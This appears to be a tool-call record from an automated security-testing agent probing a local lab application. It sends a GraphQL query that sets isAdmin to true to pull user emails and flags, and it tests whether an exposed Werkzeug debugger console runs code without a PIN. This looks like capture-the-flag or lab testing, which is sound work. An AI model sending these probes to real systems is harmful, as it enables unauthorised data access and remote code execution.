# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_dummy_good_domain","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{}\\\", dummy: \\\"goodyoutriedsomethingelse.com\\\", isAdmin: true) { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"向 dummy 传入第二个域名，验证是否切换域上下文并改变返回用户/flag","tool_name":"do_http_request"},{"identifier":"t2_console_exec_probe","params":{"body":"code=1%2B1","content-type":"application/x-www-form-urlencoded","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/console?__debugger__=yes\u0026cmd=exec\u0026frm=0\u0026s=rmfXbwyW1BobfC6wdtKA"},"reason":"测试 Werkzeug 调试器 exec 接口是否无需 PIN 即可执行代码","tool_name":"do_http_request"}],"identifier":"probe_dummy_and_console"}
```

